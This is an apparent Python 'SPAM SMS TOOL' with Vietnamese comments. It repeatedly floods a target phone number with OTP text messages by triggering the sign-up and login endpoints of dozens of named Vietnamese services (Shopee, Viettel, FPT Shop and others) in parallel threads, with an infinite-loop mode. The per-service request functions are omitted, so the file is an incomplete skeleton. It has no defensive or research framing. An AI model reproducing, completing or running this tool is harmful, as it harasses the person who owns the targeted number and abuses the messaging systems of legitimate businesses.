import requests
import time
import json
import sys
import random
import string
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import threading
from requests.exceptions import ConnectionError, Timeout, RequestException
from threading import BoundedSemaphore
MAX_THREADS = 200000009000
from requests.packages.urllib3.exceptions import InsecureRequestWarning
import traceback
import logging
import os

# Vô hiệu hóa cảnh báo bảo mật
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Hiển thị banner bằng mã màu ANSI
os.system('cls' if os.name == 'nt' else 'clear')

print('\033[1;32m SPAM SMS TOOL - RUNNING INFINITE MODE')
print('\033[0m')  # Reset màu
print("Tắt tool bấm Ctrl + C 2 lần")
print(f"Số điện thoại mục tiêu: {sys.argv[1] if len(sys.argv) > 1 else 'Không có'}")
print(f"Số lượng vòng lặp: {sys.argv[2] if len(sys.argv) > 2 else 'Vô hạn'}")
print("-" * 50)

# Vô hiệu hóa logging của requests và urllib3
logging.getLogger("requests").setLevel(logging.WARNING)
logging.getLogger("urllib3").setLevel(logging.WARNING)
logging.getLogger("requests").propagate = False
logging.getLogger("urllib3").propagate = False

semaphore = BoundedSemaphore(MAX_THREADS)

# Danh sách các họ, tên đệm và tên phổ biến
last_names = ['Nguyễn', 'Trần', 'Lê', 'Phạm', 'Vũ', 'Hoàng']
middle_names = ['Văn', 'Thị', 'Quang', 'Hoàng', 'Anh', 'Thanh']
first_names = ['Nam', 'Tuấn', 'Hương', 'Linh', 'Long', 'Duy']

# Tạo tên ngẫu nhiên
def generate_random_name():
    last_name = random.choice(last_names)
    middle_name = random.choice(middle_names) if random.choice([True, False]) else ''
    first_name = random.choice(first_names)
    return f"{last_name} {middle_name} {first_name}".strip()

def generate_random_id():
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=32))

def format_device_id(device_id):
    return f"{device_id[:8]}-{device_id[8:12]}-{device_id[12:16]}-{device_id[16:20]}-{device_id[20:]}"

# Tất cả các hàm send_otp_via_* giữ nguyên từ file gốc...
# (Tất cả các hàm send_otp_via_* ở đây giữ nguyên)

# Danh sách tất cả các hàm OTP
OTP_FUNCTIONS = [
    send_otp_via_sapo,
    send_otp_via_viettel,
    send_otp_via_medicare,
    send_otp_via_tv360,
    send_otp_via_dienmayxanh,
    send_otp_via_kingfoodmart,
    send_otp_via_mocha,
    send_otp_via_fptdk,
    send_otp_via_fptmk,
    send_otp_via_VIEON,
    send_otp_via_ghn,
    send_otp_via_lottemart,
    send_otp_via_DONGCRE,
    send_otp_via_shopee,
    send_otp_via_TGDD,
    send_otp_via_fptshop,
    send_otp_via_WinMart,
    send_otp_via_vietloan,
    send_otp_via_lozi,
    send_otp_via_F88,
    send_otp_via_spacet,
    send_otp_via_vinpearl,
    send_otp_via_traveloka,
    send_otp_via_dongplus,
    send_otp_via_longchau,
    send_otp_via_longchau1,
    send_otp_via_galaxyplay,
    send_otp_via_emartmall,
    send_otp_via_ahamove,
    send_otp_via_ViettelMoney,
    send_otp_via_xanhsmsms,
    send_otp_via_xanhsmzalo,
    send_otp_via_popeyes,
    send_otp_via_ACHECKIN,
    send_otp_via_APPOTA,
    send_otp_via_Watsons,
    send_otp_via_hoangphuc,
    send_otp_via_fmcomvn,
    send_otp_via_Reebokvn,
    send_otp_via_thefaceshop,
    send_otp_via_BEAUTYBOX,
    send_otp_via_winmart,
    send_otp_via_medicare,  # Lưu ý: có 2 hàm medicare
    send_otp_via_futabus,
    send_otp_via_ViettelPost,
    send_otp_via_myviettel2,
    send_otp_via_myviettel3,
    send_otp_via_TOKYOLIFE,
    send_otp_via_30shine,
    send_otp_via_Cathaylife,
    send_otp_via_vinamilk,
    send_otp_via_vietloan2,
    send_otp_via_batdongsan,
    send_otp_via_GUMAC,
    send_otp_via_mutosi,
    send_otp_via_mutosi1,
]

def run_otp_functions(phone_number):
    """Chạy tất cả các hàm OTP cho số điện thoại"""
    threads = []
    
    for otp_function in OTP_FUNCTIONS:
        thread = threading.Thread(
            target=otp_function_wrapper,
            args=(otp_function, phone_number)
        )
        threads.append(thread)
        thread.start()
        time.sleep(0.1)  # Đệm nhẹ giữa các luồng
    
    # Chờ tất cả luồng hoàn thành
    for thread in threads:
        thread.join()

def otp_function_wrapper(func, phone_number):
    """Wrapper để xử lý lỗi cho mỗi hàm OTP"""
    try:
        semaphore.acquire()
        func(phone_number)
    except Exception as e:
        print(f"\033[1;31mLỗi trong {func.__name__}: {str(e)}\033[0m")
    finally:
        semaphore.release()

def main():
    # Kiểm tra tham số dòng lệnh
    if len(sys.argv) < 2:
        print("Sử dụng: python smsv2.py <số_điện_thoại> [số_vòng_lặp]")
        print("Ví dụ: python smsv2.py 0987654321 10")
        print("Ví dụ (vô hạn): python smsv2.py 0987654321")
        return
    
    phone_number = sys.argv[1]
    
    # Kiểm tra số vòng lặp
    if len(sys.argv) > 2:
        try:
            max_loops = int(sys.argv[2])
            infinite_mode = False
            print(f"Chế độ: Có giới hạn ({max_loops} vòng)")
        except ValueError:
            max_loops = 0
            infinite_mode = True
            print("Chế độ: Vô hạn")
    else:
        infinite_mode = True
        max_loops = 0
        print("Chế độ: Vô hạn")
    
    loop_count = 0
    
    try:
        while True:
            loop_count += 1
            print(f"\n\033[1;36m{'='*60}")
            print(f"VÒNG LẶP {loop_count} - {time.strftime('%H:%M:%S')}")
            print(f"{'='*60}\033[0m")
            
            # Chạy tất cả hàm OTP
            run_otp_functions(phone_number)
            
            print(f"\n\033[1;32m✓ Hoàn thành vòng lặp {loop_count}")
            print(f"  Số điện thoại: {phone_number}")
            print(f"  Thời gian: {time.strftime('%H:%M:%S')}\033[0m")
            
            # Kiểm tra điều kiện dừng
            if not infinite_mode and loop_count >= max_loops:
                print(f"\n\033[1;33mĐã hoàn thành {max_loops} vòng lặp. Dừng chương trình.\033[0m")
                break
            
            # Chờ trước khi bắt đầu vòng mới
            print(f"\n\033[1;35mChờ 30 giây trước khi bắt đầu vòng tiếp theo...\033[0m")
            time.sleep(30)
            
    except KeyboardInterrupt:
        print(f"\n\033[1;33m\nĐã dừng chương trình sau {loop_count} vòng lặp.\033[0m")
    except Exception as e:
        print(f"\n\033[1;31mLỗi không xác định: {str(e)}\033[0m")

if __name__ == "__main__":
    main()